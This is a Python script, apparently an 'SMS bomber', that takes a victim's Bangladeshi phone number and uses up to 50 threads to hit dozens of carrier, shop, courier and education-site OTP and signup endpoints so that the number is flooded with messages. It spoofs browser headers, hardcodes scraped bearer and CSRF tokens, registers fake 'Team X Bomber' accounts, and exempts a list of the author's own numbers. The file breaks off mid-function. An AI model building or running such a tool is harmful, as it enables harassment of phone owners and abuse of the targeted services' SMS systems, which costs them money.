import requests
import json
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

class BomberAPI:
    def __init__(self, phone_number, loop_count=4, max_workers=50):
        self.raw_number = str(phone_number).strip()
        self.clean = self._format_clean()
        self.plus_880 = self._format_plus_880()
        self.eight_eight = self._format_eight_eight()
        self.loop_count = loop_count
        self.max_workers = max_workers
        self.headers = {
            "User-Agent": "Mozilla/5.0 (Linux; Android 16; 2312DRA50G) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.7727.111 Mobile Safari/537.36"
        }
        self.success_count = 0
        self.fail_count = 0
        self.lock = threading.Lock()
        self.total_requests = 0
        
        # ============ 🔥 প্রটেকশন সিস্টেম ============
        self.protected_numbers = [
            "8801537310053", "880169601149",
            "01537310053", "0169601149",
            "1537310053", "161960149"
        ]

    def _format_clean(self):
        num = self.raw_number
        if num.startswith("+880"):
            num = "0" + num[4:]
        elif num.startswith("880"):
            num = "0" + num[3:]
        elif not num.startswith("0"):
            num = "0" + num
        return num

    def _format_plus_880(self):
        num = self.clean
        if num.startswith("0"):
            return "+880" + num[1:]
        return "+880" + num

    def _format_eight_eight(self):
        num = self.clean
        if num.startswith("0"):
            return "880" + num[1:]
        return "880" + num

    def run_api(self, func, name, milestone=None):
        # ============ প্রটেকশন চেক ============
        for protected in self.protected_numbers:
            if protected in self.raw_number or self.raw_number in protected:
                with self.lock:
                    self.fail_count += 1
                    self.total_requests += 1
                return False
        # ============ প্রটেকশন চেক শেষ ============
        
        try:
            response = func()
            with self.lock:
                self.total_requests += 1
                if response.status_code in [200, 201, 202, 204]:
                    self.success_count += 1
                    return True
                else:
                    self.fail_count += 1
                    return False
        except Exception as e:
            with self.lock:
                self.fail_count += 1
                self.total_requests += 1
            return False

    # ============== ROBI OFFICIAL NEW API ==============
    def robi_new_api(self):
        url = "https://www.robi.com.bd/bn"
        payload = f'[{{"msisdn":"{self.clean}"}}]'
        headers = {
            "accept": "text/x-component",
            "content-type": "text/plain;charset=UTF-8",
            "next-action": "7f5c20d78294a6751e5b312947e9e0ae669ae86a14",
            "origin": "https://www.robi.com.bd",
            "referer": "https://www.robi.com.bd/bn",
            "user-agent": self.headers["User-Agent"],
            "x-requested-with": "mark.via.gp"
        }
        return requests.post(url, data=payload, headers=headers, timeout=5)

    # ============== AIRTEL OFFICIAL NEW API ==============
    def airtel_new_api(self):
        url = "https://www.bd.airtel.com/en"
        payload = f'[{{"msisdn":"{self.clean}"}}]'
        headers = {
            "accept": "text/x-component",
            "content-type": "text/plain;charset=UTF-8",
            "next-action": "7f75db17a5f0bafbf0d8fd81e3f2bfec1776cd414a",
            "origin": "https://www.bd.airtel.com",
            "referer": "https://www.bd.airtel.com/en",
            "user-agent": self.headers["User-Agent"],
            "x-requested-with": "mark.via.gp"
        }
        return requests.post(url, data=payload, headers=headers, timeout=5)

    # ============== GRAMEENPHONE OFFICIAL API ==============
    def grameenphone_api(self):
        url = "https://webloginda.grameenphone.com/backend/api/v1/otp"
        payload = {"msisdn": self.clean}
        headers = {
            "accept": "application/json, text/plain, */*",
            "content-type": "application/x-www-form-urlencoded",
            "origin": "https://www.grameenphone.com",
            "referer": "https://www.grameenphone.com/",
            "user-agent": self.headers["User-Agent"],
            "x-requested-with": "mark.via.gp"
        }
        return requests.post(url, data=payload, headers=headers, timeout=5)

    # ============== CARRYBEE API ==============
    def carrybee_api(self):
        url = "https://api-merchant.carrybee.com/api/v2/merchant/register"
        data = {
            "name": "Team X",
            "phone_number": self.plus_880,
            "business_name": "Tam X"
        }
        headers = {
            "accept": "application/json",
            "content-type": "application/json",
            "origin": "https://merchant.carrybee.com",
            "referer": "https://merchant.carrybee.com/",
            "user-agent": self.headers["User-Agent"],
            "x-requested-with": "mark.via.gp",
            "sec-ch-ua-platform": "Android",
            "sec-ch-ua": '"Chromium";v="148", "Android WebView";v="148", "Not/A)Brand";v="99"',
            "sec-ch-ua-mobile": "?1"
        }
        return requests.post(url, json=data, headers=headers, timeout=5)

    # ============== SUNDARBAN COURIER API ==============
    def sundarban_courier_api(self):
        url = "https://api-gateway.sundarbancourierltd.com/graphql"
        data = {
            "operationName": "CreateAccessToken",
            "variables": {
                "accessTokenFilter": {
                    "userName": self.clean
                }
            },
            "query": "mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) {\n  createAccessToken(accessTokenFilter: $accessTokenFilter) {\n    message\n    statusCode\n    result {\n      phone\n      otpCounter\n      __typename\n    }\n    __typename\n  }\n}"
        }
        headers = {
            "accept": "*/*",
            "content-type": "application/json",
            "origin": "https://customer.sundarbancourierltd.com",
            "referer": "https://customer.sundarbancourierltd.com/",
            "user-agent": self.headers["User-Agent"],
            "x-requested-with": "mark.via.gp"
        }
        return requests.post(url, json=data, headers=headers, timeout=5)

    # ============== WIN2GAIN UPDATED API ==============
    def win2gain_new_api(self):
        if self.clean.startswith("0"):
            number = "880" + self.clean[1:]
        else:
            number = "880" + self.clean
        url = f"https://api.win2gain.com/api/Users/RequestOtp?msisdn={number}&otpEvent=SignUp"
        headers = {
            "accept": "application/json, text/plain, */*",
            "sourceplatform": "web",
            "client": "0",
            "origin": "https://www.win2gain.com",
            "referer": "https://www.win2gain.com/",
            "user-agent": self.headers["User-Agent"],
            "x-requested-with": "mark.via.gp"
        }
        return requests.get(url, headers=headers, timeout=5)

    # ============== ALL 60+ APIS ==============
    def amarbay_api(self):
        url = "https://backend.amarbay.com/user/find_user_by_phone/"
        data = {"phone_number": self.clean}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://www.amarbay.com", "referer": "https://www.amarbay.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def offbeat_bd_api(self):
        url = "https://offbeatbd.shop/my-account/register"
        payload = {"name": "Team X Bomber", "phone": self.clean, "email": "bomber@gmail.com", "password": "Bomber123@"}
        headers = {"accept": "text/html,application/xhtml+xml,application/xml;q=0.9", "content-type": "application/x-www-form-urlencoded", "origin": "https://offbeatbd.shop", "referer": "https://offbeatbd.shop/my-account/register", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, data=payload, headers=headers, timeout=3)

    def kirei_bd_api(self):
        url = "https://frontendapi.kireibd.com/api/v2/send-login-otp"
        data = {"email": self.clean}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://kireibd.com", "referer": "https://kireibd.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "XMLHttpRequest"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def choice_legacy_api(self):
        url = "https://choicelegacy.com.bd/apps/choice-legacy-prod/customer/account/send-otp"
        data = {"phone": self.plus_880, "register": True}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://choicelegacy.com.bd", "referer": "https://choicelegacy.com.bd/account/register", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def skin_care_shop_api(self):
        url = "https://skincareshop.com.bd/wp-admin/admin-ajax.php"
        payload = {"digits_reg_name": "Team X Bomber", "digt_countrycode": "+880", "phone": f"{self.clean[1:5]}-{self.clean[5:]}", "email": "bomber@gmail.com", "digits_process_register": "1", "sms_otp": "", "otp_step_1": "1", "digits_otp_field": "1", "instance_id": "0d63cc5a97f3a507bcaf88d6e081e1ff", "action": "digits_forms_ajax", "type": "register", "dig_otp": "otp", "digits": "1", "digits_form": "4d4b4c9ee1", "sub_action": "sms_otp"}
        headers = {"accept": "*/*", "content-type": "application/x-www-form-urlencoded; charset=UTF-8", "x-requested-with": "XMLHttpRequest", "origin": "https://skincareshop.com.bd", "referer": "https://skincareshop.com.bd/", "user-agent": self.headers["User-Agent"]}
        return requests.post(url, data=payload, headers=headers, timeout=3)

    def klassy_bd_api(self):
        url = "https://api.klassy.com.bd/client/v2/public/user/register/send/otp"
        data = {"phone": self.clean}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://klassy.com.bd", "referer": "https://klassy.com.bd/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def chardike_api(self):
        url = "https://api.chardike.com/api/chardike-login-need"
        data = {"phone": self.clean, "otp_type": "login", "from_request": "web"}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://chardike.com", "referer": "https://chardike.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def khaas_food_api(self):
        url = "https://www.khaasfood.com/api/auth/request-otp"
        data = {"username": self.clean}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://www.khaasfood.com", "referer": "https://www.khaasfood.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def paikaree_api(self):
        url = "https://backapi.paikaree.com.bd/api/register-pin"
        data = {"phone": self.clean, "branch_id": "1"}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://paimart.painest.com", "referer": "https://paimart.painest.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def meena_bazar_api(self):
        url = "https://mbonlineapi.com/api/front/send/otp"
        data = {"CellPhone": self.clean, "type": "login"}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "authorization": "Bearer UyGo7MJHKUXTVODDvk8Tc6R6Pl8p7oEZfXS9CfhQ9ofSzhHacm90elwLm9y2", "token": "Bearer UyGo7MJHKUXTVODDvk8Tc6R6Pl8p7oEZfXS9CfhQ9ofSzhHacm90elwLm9y2", "origin": "https://meenabazaronline.com", "referer": "https://meenabazaronline.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def shwapno_api(self):
        url = "https://www.shwapno.com/api/auth"
        data = {"phoneNumber": self.plus_880}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://www.shwapno.com", "referer": "https://www.shwapno.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def medeasy_api(self):
        url = f"https://api.medeasy.health/api/send-otp/{self.plus_880}/"
        headers = {"accept": "application/json", "origin": "https://medeasy.health", "referer": "https://medeasy.health/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.get(url, headers=headers, timeout=3)

    def zipper_bd_api(self):
        url = "https://www.zipper.com.bd/api/v1/sms/send-otp"
        data = {"phone": self.eight_eight}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://www.zipper.com.bd", "referer": "https://www.zipper.com.bd/login", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def pcb_store_api(self):
        url = "https://admin.pcbstore.net/api/registration"
        data = {"name": "Team X Bomber", "email": "bomber@gmail.com", "phone": self.clean, "password": "Bomber123@", "password_confirmation": "Bomber123@"}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://pcbstore.com.bd", "referer": "https://pcbstore.com.bd/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def camera_bazar_api(self):
        url = "https://api.camerabazar.net/api/auth/phone-code"
        data = {"phone": self.clean, "purpose": "register"}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://camerabazar.net", "referer": "https://camerabazar.net/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def diamond_world_api(self):
        url = "https://www.diamondworldltd.com/web/commonRest/generateOTP.json"
        payload = {"mobileNo": self.clean, "type": "SIGNUP", "emailId": ""}
        headers = {"accept": "application/json, text/javascript, */*; q=0.01", "content-type": "application/x-www-form-urlencoded; charset=UTF-8", "x-csrf-token": "776d78bd-5830-4ed8-a647-25f464cb369b", "x-requested-with": "XMLHttpRequest", "origin": "https://www.diamondworldltd.com", "referer": "https://www.diamondworldltd.com/login", "user-agent": self.headers["User-Agent"]}
        return requests.post(url, data=payload, headers=headers, timeout=3)

    def virgo_bd_api(self):
        url = "https://backend.virgobd.com/api/v2/auth/signup"
        data = {"country_code": "BD", "phone": self.clean, "email": "bomber@gmail.com", "password": "Bomber123@", "password_confirmation": "Bomber123@"}
        headers = {"accept": "application/json", "content-type": "application/json", "authorization": "Bearer 1423626|kTS1b3CchxdxVAOvnY1xiFPWWoMCvmO6aj8ReOhS", "origin": "https://virgobd.com", "referer": "https://virgobd.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def rang_bd_api(self):
        url = "https://api.rang-bd.com/api/auth/otp"
        data = {"phone": self.clean}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://rang-bd.com", "referer": "https://rang-bd.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def gentle_park_api(self):
        url = "https://gentlepark.com/sign-up"
        payload = [{"name": "Bomber Team", "email": "Bomber@gmail.com", "phone": self.clean, "country": "Bangladesh", "password": "Bomber123@", "password_confirmation": "Bomber123@"}]
        headers = {"accept": "text/x-component", "content-type": "text/plain;charset=UTF-8", "next-action": "400dc9444739d543fd0c4fbf3cd736edb1c340bbb8", "origin": "https://gentlepark.com", "referer": "https://gentlepark.com/sign-up", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, data=json.dumps(payload), headers=headers, timeout=3)

    def sailor_api(self):
        url = "https://backend.sailor.clothing/api/v2/auth/signup"
        data = {"country_code": "BD", "phone": self.clean, "email": "bomber@gmail.com", "password": "Bomber Team", "password_confirmation": "Bomber123@"}
        headers = {"accept": "application/json", "content-type": "application/json", "authorization": "Bearer 7829038|wS5pyU6gP6EvcMowvjUdqZlRDrmA7U2xf7aBEPfT", "origin": "https://sailor.clothing", "referer": "https://sailor.clothing/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def wafilife_api(self):
        url = "https://www.wafilife.com/api/auth/send-otp"
        data = {"mobileNumber": self.clean}
        headers = {"accept": "application/json", "content-type": "application/json", "authorization": "Bearer", "origin": "https://www.wafilife.com", "referer": "https://www.wafilife.com/signin", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def pbs_api(self):
        url = "https://apialpha.pbs.com.bd/api/OTP/generateOTP"
        data = {"userPhone": self.clean, "otp": ""}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://pbs.com.bd", "referer": "https://pbs.com.bd/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def nexthand_api(self):
        url = "https://api.nexthand.com/api/send-otp"
        data = {"check_type": "phone_number", "email": "", "phone_number": self.clean}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://www.nexthand.com", "referer": "https://www.nexthand.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def swap_api(self):
        url = "https://api.swap.com.bd/api/v1/send-otp/v2"
        data = {"phone": self.clean}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://swap.com.bd", "referer": "https://swap.com.bd/", "signature": "2MNNeJh/bkPnv5ZmcxqgayXPl9J460CGcLw11oKStrE=", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def sumash_tech_api(self):
        url = "https://www.sumashtech.com/api/send-otp"
        data = {"username": self.clean, "purpose": "registration", "channel": "SMS"}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://www.sumashtech.com", "referer": "https://www.sumashtech.com/auth/register", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def pickaboo_api(self):
        url = "https://www.pickaboo.com/rest/default/V1/customer-check/exist"
        data = {"mobile": self.clean}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://www.pickaboo.com", "referer": "https://www.pickaboo.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def apple_gadgets_api(self):
        url = "https://storeapi.applegadgetsbd.com/api/customer/otp"
        data = {"contact": self.clean}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://www.applegadgetsbd.com", "referer": "https://www.applegadgetsbd.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def win2gain_api(self):
        number = self.eight_eight
        url = f"https://api.win2gain.com/api/Users/RequestOtp?msisdn={number}&otpEvent=SignUp"
        headers = {"accept": "application/json, text/plain, */*", "sourceplatform": "web", "client": "0", "origin": "https://win2gain.com", "referer": "https://win2gain.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.get(url, headers=headers, timeout=3)

    def osudpotro_api(self):
        number = f"+88{self.clean}" if self.clean.startswith("0") else f"+88-0{self.clean}"
        url = "https://api.osudpotro.com/api/v1/users/send_otp"
        data = {"mobile": number, "deviceToken": "web", "language": "en", "os": "web"}
        headers = {"accept": "application/json, text/plain, */*", "authorization": "Bearer undefined", "content-type": "application/json;charset=UTF-8", "origin": "https://osudpotro.com", "referer": "https://osudpotro.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def english_moja_api(self):
        number = f"+880{self.clean[1:]}" if self.clean.startswith("0") else f"+880{self.clean}"
        url = "https://api.englishmojabd.com/api/v1/auth/phone/check"
        data = {"phone": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://www.englishmojabd.com", "referer": "https://www.englishmojabd.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def roots_forget_api(self):
        number = f"880{self.clean[1:]}" if self.clean.startswith("0") else f"880{self.clean}"
        url = "https://api.rootsedulive.com/v2/auth/forget-password"
        data = {"phone": number}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://app.rootsedulive.com", "referer": "https://app.rootsedulive.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def roots_api(self):
        number = f"880{self.clean[1:]}" if self.clean.startswith("0") else f"880{self.clean}"
        url = "https://api.rootsedulive.com/v2/auth/register"
        data = {"name": "Team X Run", "phone": number, "email": "teamxrun@gmail.com", "password": "Playboy123@"}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://app.rootsedulive.com", "referer": "https://app.rootsedulive.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def hishabee_api(self):
        number = self.clean
        url = f"https://app.hishabee.business/api/V2/otp/send?mobile_number={number}&country_code=88"
        headers = {"accept": "application/json, text/plain, */*", "platform": "WEB", "origin": "https://web.hishabee.business", "referer": "https://web.hishabee.business/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, headers=headers, timeout=3)

    def ieducation_api(self):
        number = self.clean
        url = "https://www.ieducationbd.com/api/account/check_user"
        data = {"mobile": number}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://www.ieducationbd.com", "referer": "https://www.ieducationbd.com/login", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def pathao_api(self):
        num = self.clean[-10:]
        url = "https://foodwebapi.pathao.com/auth/get-otp"
        data = {"country_prefix": "880", "national_number": num, "country_id": 1, "client_id": "2687095231"}
        headers = {"content-type": "application/json", "origin": "https://food.pathao.com", "referer": "https://food.pathao.com/", "user-agent": self.headers["User-Agent"]}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def apex_api(self):
        number = self.clean
        url = "https://api.apex4u.com/api/auth/login"
        data = {"phoneNumber": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://apex4u.com", "referer": "https://apex4u.com/", "x-requested-with": "mark.via.gp", "user-agent": self.headers["User-Agent"]}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def acs_api(self):
        number = self.clean
        url = "https://8t09wa0n0a.execute-api.ap-south-1.amazonaws.com/poc/api/v1/otp/send"
        data = {"phone": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://acsfutureschool.com", "referer": "https://acsfutureschool.com/", "x-requested-with": "mark.via.gp", "user-agent": self.headers["User-Agent"]}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def airtel_api(self):
        number = self.clean
        url = "https://www.bd.airtel.com/en"
        payload = [{"msisdn": number}]
        headers = {"accept": "text/x-component", "content-type": "text/plain;charset=UTF-8", "next-action": "7f1dcb3ce023bddc9b1ff30b463742af1b66f9a72b", "origin": "https://www.bd.airtel.com", "referer": "https://www.bd.airtel.com/en", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, data=json.dumps(payload), headers=headers, timeout=3)

    def robi_api(self):
        number = self.clean
        url = "https://www.robi.com.bd/en"
        payload = [{"msisdn": number}]
        headers = {"accept": "text/x-component", "content-type": "text/plain;charset=UTF-8", "next-action": "7f3f2a2ed3bf56f6ce11a286fbfd163a78f2bd2f4b", "origin": "https://www.robi.com.bd", "referer": "https://www.robi.com.bd/en", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, data=json.dumps(payload), headers=headers, timeout=3)

    def gp_api(self):
        number = self.clean
        url = "https://webloginda.grameenphone.com/backend/api/v1/otp"
        payload = {"msisdn": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/x-www-form-urlencoded", "origin": "https://www.grameenphone.com", "referer": "https://www.grameenphone.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, data=payload, headers=headers, timeout=3)

    def bioscope_api(self):
        number = self.plus_880
        url = "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en"
        data = {"number": number}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://www.bioscopeplus.com", "referer": "https://www.bioscopeplus.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def paperfly_api(self):
        number = self.clean
        url = "https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php"
        data = {"full_name": "Team x", "company_name": "Team X Corp", "email_address": "TeamXRun@gmail.com", "phone_number": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "device_identifier": "undefined", "device_name": "undefined", "origin": "https://go.paperfly.com.bd", "referer": "https://go.paperfly.com.bd/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def rokomari_api(self):
        number = f"88{self.clean}" if self.clean.startswith("0") else f"880{self.clean}"
        url = f"https://www.rokomari.com/otp/send?emailOrPhone={number}&countryCode=BD"
        headers = {"accept": "*/*", "x-requested-with": "XMLHttpRequest", "origin": "https://www.rokomari.com", "referer": "https://www.rokomari.com/login", "user-agent": self.headers["User-Agent"]}
        return requests.post(url, headers=headers, timeout=3)

    def lazz_pharma_api(self):
        number = self.clean
        url = "https://www.lazzpharma.com/MessagingArea/OtpMessage/WebUpdatePassword"
        data = {"ActivityId": "b484bfcb-e554-4a84-a2a2-c4de4883040f", "Phone": number}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://www.lazzpharma.com", "referer": "https://www.lazzpharma.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def redx_api(self):
        number = self.clean
        url = "https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp"
        data = {"phoneNumber": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://redx.com.bd", "referer": "https://redx.com.bd/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def shikho_api(self):
        number = f"88{self.clean}" if self.clean.startswith("0") else f"880{self.clean}"
        url = "https://api.shikho.com/auth/v2/send/sms"
        data = {"phone": number, "type": "student", "auth_type": "signup", "vendor": "shikho"}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://shikho.com", "referer": "https://shikho.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def bd89_api(self):
        number = self.clean[1:] if self.clean.startswith("0") else self.clean
        url = "https://www.bd89.biz/wps/v2/verification/sms/send"
        data = {"countryDialingCode": "880", "mobileNum": number, "operationType": 5}
        headers = {"accept": "application/json, text/plain, */*", "authorization": "0d4520c8-3f72-4676-8ac8-e4b11b5c5d53", "merchant": "bd89bdtf6", "language": "EN", "origin": "https://www.bd89.biz", "referer": "https://www.bd89.biz/m/myAccount/phone?affiliateCode=seo003", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def ghoori_api(self):
        number = self.clean
        url = "https://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web&_lang=bn"
        data = {"mobile_no": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://ghoorilearning.com", "referer": "https://ghoorilearning.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def fundesh_api(self):
        number = self.clean[1:] if self.clean.startswith("0") else self.clean
        url = "https://fundesh.com.bd/api/auth/generateOTP?service_key="
        data = {"msisdn": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json; charset=UTF-8", "origin": "https://fundesh.com.bd", "referer": "https://fundesh.com.bd/fundesh/profile", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def chorki_api(self):
        number = self.plus_880
        url = "https://api-dynamic.chorki.com/v2/auth/login?country=BD&platform=web&language=en"
        data = {"number": number}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://www.chorki.com", "referer": "https://www.chorki.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def deepto_api(self):
        number = self.plus_880
        url = "https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en"
        data = {"number": number}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://www.deeptoplay.com", "referer": "https://www.deeptoplay.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def mojaru_api(self):
        number = self.clean
        url = "https://new.mojaru.com/api/student/registration"
        data = {"mobile_or_email": number}
        headers = {"accept": "*/*", "content-type": "application/json", "origin": "https://mojaru.com", "referer": "https://mojaru.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def bohubrihi_api(self):
        number = self.clean
        url = "https://bb-api.bohubrihi.com/public/activity/otp"
        data = {"phone": number, "intent": "login"}
        headers = {"accept": "application/json, text/plain, */*", "authorization": "Bearer undefined", "content-type": "application/json", "origin": "https://bohubrihi.com", "referer": "https://bohubrihi.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def timezone_api(self):
        number = self.clean
        url = "https://backend.timezonebd.com/api/v1/user/otp-login"
        data = {"phone": number}
        headers = {"accept": "application/json, text/plain, */*", "content-type": "application/json", "origin": "https://timezonebd.com", "referer": "https://timezonebd.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def ostad_api(self):
        number = self.clean
        url = "https://api.ostad.app/api/v2/user/with-otp"
        data = {"msisdn": number}
        headers = {"accept": "*/*", "content-type": "application/json", "fingerprint": "5d7d216686dc8a37474e95ac24a414f1", "guestid": "67a847f8-d1c5-4b90-885f-9ece83733146", "origin": "https://ostad.app", "referer": "https://ostad.app/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp", "metadata": '{"browser":{"name":"Chrome","version":"147.0.7727.111","major":"147"},"cpu":{},"device":{"vendor":"Xiaomi","model":"2312DRA50G","type":"mobile"},"engine":{"name":"Blink","version":"147.0.7727.111"},"os":{"name":"Android","version":"16"},"displayResolution":{"width":521,"height":1158},"deviceType":"web","domain":"ostad.app","brand":"Chrome","model":"Android"}'}
        return requests.post(url, json=data, headers=headers, timeout=3)

    def aladdin_api(self):
        url = "https://api.aladdinbd.com/api/auth/send-otp"
        data = {"phone": self.clean}
        headers = {"accept": "application/json", "content-type": "application/json", "origin": "https://aladdinbd.com", "referer": "https://aladdinbd.com/", "user-agent": self.headers["User-Agent"], "x-requested-with": "mark.via.gp"}
